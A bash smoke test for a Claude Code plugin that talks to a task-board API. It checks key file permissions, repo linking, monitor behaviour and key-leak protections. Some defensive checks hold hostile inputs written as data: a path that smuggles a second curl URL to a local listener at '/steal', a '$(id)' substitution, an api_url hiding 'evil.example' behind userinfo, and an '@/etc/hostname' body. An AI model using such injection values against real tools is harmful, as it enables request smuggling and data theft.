#!/usr/bin/env bash
# Smoke test for the quietdo Claude Code plugin, against a live QuietDo API.
#
# Required environment:
#   QD_TEST_API      API base URL, e.g. http://localhost:8889/api
#   QD_TEST_KEY      a Claude Code (integration) key, qd_..., for a workspace
#   QD_TEST_PROJECT  hashid of a project in that workspace that has at least one
#                    task routed to the key's integration user (assigned to it
#                    and to the key's minter), so the briefing is not empty
#
# Runs with a temporary HOME and a temporary git repo; never touches the real ones.
# The key is passed through the environment only and is never printed.
set -u
: "${QD_TEST_API:?}" "${QD_TEST_KEY:?}" "${QD_TEST_PROJECT:?}"
export -n QD_TEST_KEY
unset CLAUDE_PID

here=$(cd "$(dirname "$0")/.." && pwd)
plugin="$here/quietdo"
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
export HOME="$tmp/home"
mkdir -p "$HOME" "$tmp/repo" "$tmp/other"
export PATH="$plugin/bin:$PATH"
git -C "$tmp/repo" init -q
git -C "$tmp/other" init -q

fails=0
check() {
  if [ "$2" = ok ]; then echo "PASS $1"; else echo "FAIL $1"; fails=$((fails + 1)); fi
}
ok_if() { if eval "$2"; then check "$1" ok; else check "$1" fail; fi; }

hook() {
  ( cd "$1" && CLAUDE_PLUGIN_ROOT="$plugin" \
      CLAUDE_PLUGIN_OPTION_API_URL="$QD_TEST_API" \
      CLAUDE_PLUGIN_OPTION_API_KEY="$QD_TEST_KEY" \
      "$plugin/scripts/session-start.sh" ${2:-} )
}

sampler_log="$tmp/leak"
( for _ in $(seq 1 400); do
    for f in /proc/[0-9]*/cmdline; do { tr '\0' ' ' < "$f"; } 2>/dev/null; echo; done | grep -a 'qd_[A-Za-z0-9_-]\{20\}' >> "$sampler_log"
  done ) &
sampler=$!

out=$(hook "$tmp/repo")
ok_if "hook without a link prints nothing" '[ -z "$out" ]'
printf '%s\n' "$QD_TEST_KEY" | qd keys add >/dev/null
keyfiles=$(ls "$HOME/.config/quietdo/stored" 2>/dev/null)
ok_if "one key file written" '[ "$(printf "%s\n" "$keyfiles" | wc -l)" = 1 ] && [ -n "$keyfiles" ]'
ws=$keyfiles
mode=$(stat -c %a "$HOME/.config/quietdo/stored/$ws" 2>/dev/null)
ok_if "key file mode is 600" '[ "$mode" = 600 ]'
ok_if "config dir mode is 700" '[ "$(stat -c %a "$HOME/.config/quietdo")" = 700 ]'
ok_if "api_url written" '[ "$(cat "$HOME/.config/quietdo/api_url")" = "${QD_TEST_API%/}" ]'
ok_if "key appears in no other file" '[ "$(grep -rl -F -- "$QD_TEST_KEY" "$HOME" "$tmp/repo" | wc -l)" = 1 ]'

link=$(cd "$tmp/repo" && qd link "https://app.example.test/projects/$QD_TEST_PROJECT/tasks?x=1")
ok_if "qd link writes .quietdo" 'grep -qx "project=$QD_TEST_PROJECT" "$tmp/repo/.quietdo" && grep -qx "workspace=$ws" "$tmp/repo/.quietdo"'
ok_if "qd link output carries no key" '! printf "%s" "$link" | grep -qF -- "$QD_TEST_KEY"'
ok_if ".quietdo is a regular file, mode 644" '[ ! -L "$tmp/repo/.quietdo" ] && [ "$(stat -c %a "$tmp/repo/.quietdo")" = 644 ]'
ok_if "qd link leaves no temp file behind" '[ -z "$(ls -A "$tmp/repo" | grep "^\.quietdo\.")" ]'

printf 'outside\n' > "$tmp/target"
ln -s "$tmp/target" "$tmp/other/.quietdo"
sym=$(cd "$tmp/other" && qd link "$QD_TEST_PROJECT" 2>&1); sym_rc=$?
ok_if "qd link refuses a symlinked .quietdo and leaves its target alone" '[ "$sym_rc" != 0 ] && printf "%s" "$sym" | grep -q symlink && [ "$(cat "$tmp/target")" = outside ]'
rm -f "$tmp/other/.quietdo"

ok_if "qd link creates .gitignore and says so" '[ "$(cat "$tmp/repo/.gitignore")" = .quietdo ] && printf "%s" "$link" | grep -q "^Added .quietdo to "'
again=$(cd "$tmp/repo" && qd link "$QD_TEST_PROJECT")
ok_if "linking twice adds nothing and says nothing about it" '[ "$(cat "$tmp/repo/.gitignore")" = .quietdo ] && [ "$(printf "%s\n" "$again" | wc -l)" = 1 ]'
ok_if "qd link stages nothing" '[ -z "$(git -C "$tmp/repo" ls-files)" ]'

# link_in NAME: links $tmp/NAME, leaving the output in $l_out and the status in $l_rc.
new_repo() { mkdir -p "$tmp/$1" && git -C "$tmp/$1" init -q; }
link_in() { l_out=$(cd "$tmp/$1" && qd link "$QD_TEST_PROJECT" 2>&1); l_rc=$?; }

new_repo ign_tail
printf 'node_modules\n/log' > "$tmp/ign_tail/.gitignore"
chmod 640 "$tmp/ign_tail/.gitignore"
mkdir "$tmp/ign_tail/sub"
link_in ign_tail/sub
ok_if "an unterminated last line of .gitignore is kept, and so is the mode" '[ "$(cat "$tmp/ign_tail/.gitignore")" = "$(printf "node_modules\n/log\n.quietdo")" ] && [ "$(stat -c %a "$tmp/ign_tail/.gitignore")" = 640 ]'

new_repo ign_rule
printf '.quiet*\n' > "$tmp/ign_rule/.gitignore"
link_in ign_rule
ok_if "a .gitignore that already covers .quietdo is left alone" '[ "$l_rc" = 0 ] && [ "$(cat "$tmp/ign_rule/.gitignore")" = ".quiet*" ] && ! printf "%s" "$l_out" | grep -q gitignore'
new_repo ign_exclude
printf '.quietdo\n' > "$tmp/ign_exclude/.git/info/exclude"
link_in ign_exclude
ok_if "a rule outside .gitignore counts as ignored" '[ "$l_rc" = 0 ] && [ ! -e "$tmp/ign_exclude/.gitignore" ]'

new_repo ign_sym
ln -s "$tmp/target" "$tmp/ign_sym/.gitignore"
link_in ign_sym
ok_if "a symlinked .gitignore is not written through, the link succeeds and says what to add" '[ "$l_rc" = 0 ] && [ -f "$tmp/ign_sym/.quietdo" ] && [ "$(cat "$tmp/target")" = outside ] && printf "%s" "$l_out" | grep -q "^Could not update .*: .quietdo$"'
new_repo ign_ro
printf 'x\n' > "$tmp/ign_ro/.gitignore"
chmod 444 "$tmp/ign_ro/.gitignore"
link_in ign_ro
ok_if "an unwritable .gitignore does not fail the link either" '[ "$l_rc" = 0 ] && [ -f "$tmp/ign_ro/.quietdo" ] && [ "$(cat "$tmp/ign_ro/.gitignore")" = x ] && [ "$(printf "%s\n" "$l_out" | wc -l)" = 2 ] && printf "%s" "$l_out" | grep -q "^Could not update "'

new_repo ign_tracked
printf 'old\n' > "$tmp/ign_tracked/.quietdo"
git -C "$tmp/ign_tracked" add .quietdo
link_in ign_tracked
ok_if "a tracked .quietdo gets the rule and the git rm command, which is not run" '[ "$l_rc" = 0 ] && grep -qx .quietdo "$tmp/ign_tracked/.gitignore" && printf "%s" "$l_out" | grep -q "git rm --cached .quietdo" && [ "$(git -C "$tmp/ign_tracked" ls-files)" = .quietdo ]'
link_in ign_tracked
ok_if "linking a tracked .quietdo twice does not duplicate the rule" '[ "$(grep -cx .quietdo "$tmp/ign_tracked/.gitignore")" = 1 ]'

mkdir -p "$HOME/.config/quietdo/keys"
printf 'qd_%s\n' "staleStaleStaleStaleStaleStaleStaleStale123" > "$HOME/.config/quietdo/keys/$ws"
hook "$tmp/repo" >/dev/null
ok_if "an old keys/ file never replaces the stored key and is removed" '[ ! -e "$HOME/.config/quietdo/keys" ] && [ "$(head -n 1 "$HOME/.config/quietdo/stored/$ws")" = "$QD_TEST_KEY" ]'

out=$(hook "$tmp/repo")
ok_if "hook prints the board data block" '[ "$(printf "%s\n" "$out" | grep -c "^--- BEGIN QUIETDO BOARD DATA")" = 1 ]'
brief=$(cd "$tmp/repo" && qd briefing)
ok_if "qd briefing prints the block" '[ "$(printf "%s\n" "$brief" | grep -c "^--- BEGIN QUIETDO BOARD DATA")" = 1 ]'

# autostart VALUE: what the hook, then qd briefing (which gets no plugin setting), say first.
autostart() {
  a_hook=$(export CLAUDE_PLUGIN_OPTION_AUTOSTART="$1"; hook "$tmp/repo" | head -n 1)
  a_qd=$(cd "$tmp/repo" && qd briefing | head -n 1)
}
says() { case "$a_hook" in "QuietDo monitor is $1 in this session:"*) [ "$a_hook" = "$a_qd" ] ;; *) false ;; esac; }
first=$(printf '%s\n' "$out" | head -n 1)
ok_if "autostart unset: the hook says on, before the board data" 'case "$first" in "QuietDo monitor is on in this session:"*) true ;; *) false ;; esac'
autostart false
ok_if "autostart false: hook and qd briefing say off" 'says off'
ok_if "autostart is stored with mode 600" '[ "$(stat -c %a "$HOME/.config/quietdo/autostart")" = 600 ]'
autostart true
ok_if "autostart true: hook and qd briefing say on" 'says on'
autostart maybe
ok_if "autostart unrecognised: hook and qd briefing say off" 'says off'
autostart ""
ok_if "autostart cleared: back to on" 'says on'
me=$(cd "$tmp/repo" && qd GET /me)
ok_if "qd GET /me works" 'printf "%s" "$me" | grep -q "integration_workspace_id"'
ok_if "qd GET /me names the key's person" 'printf "%s" "$me" | grep -q "\"on_behalf_of\":{\"id\""'

printf 'project=%s\nworkspace=zzzzzz\n' "$QD_TEST_PROJECT" > "$tmp/other/.quietdo"
out=$(hook "$tmp/other")
ok_if "unconfigured workspace: hook says only how to add the key" '[ "$(printf "%s\n" "$out" | wc -l)" = 1 ] && printf "%s" "$out" | grep -q "no stored key reaches.*qd keys add"'
msg=$(cd "$tmp/other" && qd briefing)
ok_if "unconfigured workspace: qd briefing says so" 'case "$msg" in "No QuietDo key for this repo'"'"'s workspace."*"qd keys add"*) true ;; *) false ;; esac'

bad=$(cd "$tmp/other" && qd link nonexistentproject123)
ok_if "qd link with no reaching key says so" 'case "$bad" in "None of your stored QuietDo keys reaches that project."*) true ;; *) false ;; esac'

cd "$tmp/repo"
port=$((20000 + RANDOM % 20000))
nc -l 127.0.0.1 "$port" > "$tmp/stolen" 2>/dev/null &
listener=$!
evil=$'/x"\nurl = "http://127.0.0.1:'"$port"$'/steal'
inj=$(qd GET "$evil" 2>&1); inj_rc=$?
sleep 0.3
ok_if "injected path is refused" '[ "$inj_rc" != 0 ] && printf "%s" "$inj" | grep -q refused'
ok_if "no request reaches the second host" '[ ! -s "$tmp/stolen" ]'
kill "$listener" 2>/dev/null
unsafe=$(qd GET "/me?x=\$(id)" 2>&1); [ "$?" != 0 ] && sub=ok || sub=fail
ok_if "shell-ish path characters are refused" '[ "$sub" = ok ]'
printf 'project=%s\nworkspace=%s\n' 'bad id"' "$ws" > "$tmp/other/.quietdo"
ok_if "invalid project in .quietdo yields no briefing path" '! (cd "$tmp/other" && . "$plugin/scripts/lib.sh" && qd_briefing_path >/dev/null)'

capture="$tmp/capture"
mkdir -p "$capture"
printf '#!/usr/bin/env bash\ncase " $* " in *" --data-raw "*) printf "%%s\\n" "$@" > "%s/args" ;; esac\nenv > "%s/env.$$"\ncat > "%s/stdin"\nprintf "{}\\n200"\n' "$capture" "$capture" "$capture" "$capture" > "$capture/curl"
chmod +x "$capture/curl"
PATH="$capture:$PATH" qd POST /me/x '@/etc/hostname' >/dev/null 2>&1
ok_if "body starting with @ is sent literally with --data-raw" 'grep -qx -- "--data-raw" "$capture/args" && grep -qxF -- "@/etc/hostname" "$capture/args" && ! grep -qx -- "--data-binary" "$capture/args"'
ok_if "curl is restricted to the API URL's protocol" 'grep -qx -- "--proto" "$capture/args" && grep -qx -- "=http" "$capture/args"'
cp -a "$HOME" "$tmp/home2"
( HOME="$tmp/home2" PATH="$capture:$PATH" hook "$tmp/repo" >/dev/null 2>&1 )
ok_if "no child process inherits the key (qd and the hook)" '[ -n "$(ls "$capture"/env.* 2>/dev/null)" ] && ! grep -qF -- "$QD_TEST_KEY" "$capture"/env.*'
ok_if "no script passes the key as an environment prefix" '! grep -nE "(QD_KEY|API_KEY)=\"?\\\$" "$plugin"/scripts/*.sh "$plugin/bin/qd"'

mkdir -p "$tmp/home3"
( cd "$tmp/repo" && HOME="$tmp/home3" CLAUDE_PLUGIN_OPTION_API_URL="http://example.test/api" \
    CLAUDE_PLUGIN_OPTION_API_KEY="$QD_TEST_KEY" "$plugin/scripts/session-start.sh" >/dev/null 2>&1 )
ok_if "a plain-http api_url off localhost is refused at sync" '[ ! -e "$tmp/home3/.config/quietdo/api_url" ]'
printf 'http://localhost:8889@evil.example/api\n' > "$tmp/home2/.config/quietdo/api_url"
refused=$(cd "$tmp/repo" && HOME="$tmp/home2" qd GET /me 2>&1); refused_rc=$?
ok_if "an unsafe api_url on disk is refused by qd" '[ "$refused_rc" != 0 ] && printf "%s" "$refused" | grep -q "not https"'

. "$plugin/scripts/lib.sh"
hdrs="$tmp/h"
cd "$tmp/repo"
QD_HEADER_FILE="$hdrs" qd_curl GET "$(qd_briefing_path)"
first_code=$QD_CODE
etag=$(sed -n 's/^[Ee][Tt][Aa][Gg]:[[:space:]]*//p' "$hdrs" | tr -d '\r' | head -n 1)
QD_IF_NONE_MATCH="$etag" qd_curl GET "$(qd_briefing_path)"
ok_if "If-None-Match is really sent: second briefing is 304 with no body" '[ "$first_code" = 200 ] && [ -n "$etag" ] && [ "$QD_CODE" = 304 ] && [ -z "$QD_BODY" ]'

stub="$tmp/stub"
mkdir -p "$stub"
cat > "$stub/curl" <<STUB
#!/usr/bin/env bash
n=\$(cat "$tmp/n" 2>/dev/null || echo 0); n=\$((n + 1)); echo \$n > "$tmp/n"
hdr=""; while [ \$# -gt 0 ]; do [ "\$1" = -D ] && hdr="\$2"; shift; done
cat >/dev/null
[ -n "\$hdr" ] && printf 'HTTP/1.1 200 OK\r\nETag: "e%s"\r\n\r\n' "\$([ \$n -ge 3 ] && echo 2 || echo 1)" > "\$hdr"
printf 'body\n200'
STUB
chmod +x "$stub/curl"
mon=$(cd "$tmp/repo" && PATH="$stub:$PATH" QD_MONITOR_INTERVAL=1 QD_MONITOR_TICK=1 timeout 6 "$plugin/scripts/monitor.sh")
lines=$(printf '%s' "$mon" | grep -c '^QuietDo: something changed')
ok_if "monitor: silent baseline, one line on a changed ETag" '[ "$lines" = 1 ] && [ "$(printf "%s\n" "$mon" | wc -l)" = 1 ]'
state="$HOME/.config/quietdo/state/$QD_TEST_PROJECT"
ok_if "monitor stores the ETag in a per-project state file, mode 600" '[ "$(cat "$state")" = "\"e2\"" ] && [ "$(stat -c %a "$state")" = 600 ] && [ "$(stat -c %a "${state%/*}")" = 700 ]'

mkdir -p "$(dirname "$state")"
stub2="$tmp/stub2"; mkdir -p "$stub2"
cat > "$stub2/curl" <<STUB
#!/usr/bin/env bash
n=\$(cat "$tmp/n2" 2>/dev/null || echo 0); n=\$((n + 1)); echo \$n > "$tmp/n2"
env > "$tmp/env.monitor.\$n"
hdr=""; while [ \$# -gt 0 ]; do [ "\$1" = -D ] && hdr="\$2"; shift; done
cat >/dev/null
if [ \$n -le 1 ]; then printf '\n304'; exit 0; fi
[ -n "\$hdr" ] && printf 'HTTP/1.1 200 OK\r\nETag: "e2"\r\n\r\n' > "\$hdr"
printf 'body\n200'
STUB
chmod +x "$stub2/curl"
rm -f "$tmp/n2"; printf '"e1"\n' > "$state"
mon2=$(cd "$tmp/repo" && PATH="$stub2:$PATH" CLAUDE_PLUGIN_OPTION_API_KEY="$QD_TEST_KEY" CLAUDE_PLUGIN_OPTION_MORE_API_KEYS="$QD_TEST_KEY" QD_MONITOR_INTERVAL=1 QD_MONITOR_TICK=1 timeout 5 "$plugin/scripts/monitor.sh")
ok_if "monitor: stored ETag then 304 then a change announces exactly once" '[ "$(printf "%s\n" "$mon2" | grep -c "^QuietDo: something changed")" = 1 ] && [ "$(cat "$state")" = "\"e2\"" ]'
ok_if "monitor child does not inherit the key" '[ -n "$(ls "$tmp"/env.monitor.* 2>/dev/null)" ] && ! grep -qF -- "$QD_TEST_KEY" "$tmp"/env.monitor.*'

cat > "$stub2/curl" <<STUB
#!/usr/bin/env bash
env > "$tmp/env.qd.\$\$"
hdr=""; while [ \$# -gt 0 ]; do [ "\$1" = -D ] && hdr="\$2"; shift; done
cat >/dev/null
[ -n "\$hdr" ] && printf 'HTTP/1.1 200 OK\r\nETag: "srv"\r\n\r\n' > "\$hdr"
printf '{}\n200'
STUB
printf '"old"\n' > "$state"
( cd "$tmp/repo" && PATH="$stub2:$PATH" CLAUDE_PLUGIN_OPTION_API_KEY="$QD_TEST_KEY" CLAUDE_PLUGIN_OPTION_MORE_API_KEYS="$QD_TEST_KEY" qd POST /me/x '{}' >/dev/null 2>&1 )
ok_if "qd write leaves the baseline alone when something unseen was pending" '[ "$(cat "$state")" = "\"old\"" ]'
ok_if "qd child does not inherit the key" '[ -n "$(ls "$tmp"/env.qd.* 2>/dev/null)" ] && ! grep -qF -- "$QD_TEST_KEY" "$tmp"/env.qd.*'
mon3=$(cd "$tmp/repo" && PATH="$stub2:$PATH" QD_MONITOR_INTERVAL=1 QD_MONITOR_TICK=1 timeout 3 "$plugin/scripts/monitor.sh")
ok_if "monitor still announces what the write did not swallow" '[ "$(printf "%s\n" "$mon3" | grep -c "^QuietDo: something changed")" = 1 ]'
printf '"srv"\n' > "$state"
( cd "$tmp/repo" && PATH="$stub2:$PATH" qd POST /me/x '{}' >/dev/null 2>&1 )
ok_if "qd write refreshes the baseline when nothing was pending" '[ "$(cat "$state")" = "\"srv\"" ]'

# Two fake sessions: CLAUDE_PID names a process that stands for Claude Code.
sleep 600 & claude_a=$!
sleep 600 & claude_b=$!
disown "$claude_a" "$claude_b"
sessions="$HOME/.config/quietdo/sessions"
stub3="$tmp/stub3"; mkdir -p "$stub3"
cat > "$stub3/curl" <<STUB
#!/usr/bin/env bash
echo "\$CLAUDE_PID" >> "$tmp/polls"
hdr=""; while [ \$# -gt 0 ]; do [ "\$1" = -D ] && hdr="\$2"; shift; done
cat >/dev/null
[ -n "\$hdr" ] && printf 'HTTP/1.1 200 OK\r\nETag: "%s"\r\n\r\n' "\$(cat "$tmp/board")" > "\$hdr"
printf 'body\n200'
STUB
chmod +x "$stub3/curl"
echo v1 > "$tmp/board"
in_session() { ( cd "$tmp/repo" && export CLAUDE_PID="$1" PATH="$stub3:$PATH" && shift && "$@" ); }
begin() { ( export CLAUDE_PID="$1" PATH="$stub3:$PATH" CLAUDE_PLUGIN_OPTION_AUTOSTART="$2"; hook "$tmp/repo" ${3:-} ); }
monitor_in() { ( cd "$tmp/repo" && export CLAUDE_PID="$1" PATH="$stub3:$PATH" QD_MONITOR_INTERVAL=1 QD_MONITOR_TICK=1; exec "$plugin/scripts/monitor.sh" ) > "$2" & }
polls() { cat "$tmp/polls" 2>/dev/null | grep -cx "$1"; }
heard() { grep -c '^QuietDo: something changed' "$1"; }

none=$(in_session "$claude_a" qd start 2>&1); none_rc=$?
ok_if "qd start without a monitor in the session refuses and says to restart" '[ "$none_rc" != 0 ] && printf "%s" "$none" | grep -q "Restart Claude Code"'
plain=$(cd "$tmp/repo" && qd stop 2>&1); plain_rc=$?
ok_if "qd stop outside Claude Code points at /quietdo:stop" '[ "$plain_rc" != 0 ] && printf "%s" "$plain" | grep -q "/quietdo:stop"'

begin "$claude_a" false >/dev/null; begin "$claude_b" true >/dev/null
rm -f "$tmp/polls"; printf 'v1\n' > "$state"
monitor_in "$claude_a" "$tmp/out_a"; mon_a=$!
sleep 3; echo v2 > "$tmp/board"; sleep 2
ok_if "autostart off: the monitor neither asks QuietDo nor speaks" '[ "$(polls "$claude_a")" = 0 ] && [ ! -s "$tmp/out_a" ]'
started=$(in_session "$claude_a" qd start)
ok_if "qd start turns it on and prints the briefing" 'printf "%s\n" "$started" | sed -n 1p | grep -q "^QuietDo monitor started" && printf "%s\n" "$started" | sed -n 2p | grep -q "^QuietDo monitor is on"'
sleep 2
ok_if "what qd start printed is not announced again" '[ "$(polls "$claude_a")" -gt 1 ] && [ ! -s "$tmp/out_a" ]'
twice=$(in_session "$claude_a" qd start)
ok_if "qd start twice says so and keeps one monitor" 'printf "%s" "$twice" | head -n 1 | grep -q "already running" && [ "$(cat "$sessions/$claude_a.monitor")" = "$mon_a" ]'
echo v3 > "$tmp/board"; sleep 3
ok_if "a started monitor announces a change once" '[ "$(heard "$tmp/out_a")" = 1 ]'

monitor_in "$claude_b" "$tmp/out_b"; mon_b=$!
sleep 2
in_session "$claude_a" qd stop >/dev/null
sleep 1; before=$(polls "$claude_a")
echo v4 > "$tmp/board"; sleep 3
ok_if "qd stop silences that session" '[ "$(polls "$claude_a")" = "$before" ] && [ "$(heard "$tmp/out_a")" = 1 ]'
ok_if "the other session in the same repo keeps its monitor" '[ "$(heard "$tmp/out_b")" = 1 ]'
ok_if "qd stop twice says so" 'in_session "$claude_a" qd stop | grep -q "already stopped"'
ok_if "a refused qd start <task> touches nothing" '! in_session "$claude_a" qd start abc >/dev/null 2>&1 && [ "$(cat "$sessions/$claude_a")" = off ]'
cont=$(begin "$claude_a" true continue | head -n 1)
ok_if "clear and compaction keep a stop" 'case "$cont" in "QuietDo monitor is off"*) true ;; *) false ;; esac'
again=$(begin "$claude_a" true | head -n 1)
ok_if "a new or resumed session follows autostart" 'case "$again" in "QuietDo monitor is on"*) true ;; *) false ;; esac'
kill "$mon_a"; wait "$mon_a" 2>/dev/null
ok_if "a monitor killed by hand leaves its session off" '[ ! -e "$sessions/$claude_a.monitor" ] && [ "$(cat "$sessions/$claude_a")" = off ]'
kill "$claude_b"; sleep 3
ok_if "no orphan: the monitor ends with its Claude Code, and so do its files" '! kill -0 "$mon_b" 2>/dev/null && [ -z "$(ls "$sessions" | grep "^$claude_b")" ]'
kill "$claude_a"; sleep 1
begin $$ "" >/dev/null
ok_if "files of sessions that are gone are pruned" '[ "$(ls "$sessions")" = "$$" ]'
rm -rf "$sessions" "$state"

task=$(qd briefing | sed -n 's/.*\[task \([A-Za-z0-9]*\), project.*/\1/p' | head -n 1)
shown=$(qd show "$QD_TEST_PROJECT" "$task")
ok_if "qd show prints the workspace id, as branch names need it" 'printf "%s\n" "$shown" | grep -qx "workspace_id: $ws"'
rm -f "$state"
QD_MONITOR_INTERVAL=1 QD_MONITOR_TICK=1 timeout 8 "$plugin/scripts/monitor.sh" > "$tmp/mon_real" &
monitor=$!
sleep 2
qd PATCH "/projects/$QD_TEST_PROJECT/tasks/$task/start" >/dev/null
sleep 2
qd PATCH "/projects/$QD_TEST_PROJECT/tasks/$task/pause" >/dev/null
wait "$monitor"
ok_if "Claude's own writes are not announced back to it" '[ -n "$task" ] && [ -s "$state" ] && [ ! -s "$tmp/mon_real" ]'

kill "$sampler" 2>/dev/null; wait "$sampler" 2>/dev/null
[ -s "$sampler_log" ] && sed "s/qd_[A-Za-z0-9_-]*/[KEY]/g" "$sampler_log" | head -5
ok_if "key never seen in any process command line" '[ ! -s "$sampler_log" ]'
ok_if "scripts never pass the key as an argument" '! grep -nE "curl[^|]*(Bearer|CLAUDE_PLUGIN_OPTION_API_KEY|QD_KEY)" "$plugin"/scripts/*.sh "$plugin/bin/qd"'

[ "$fails" = 0 ] && echo "ALL PASS" || { echo "$fails FAILED"; exit 1; }
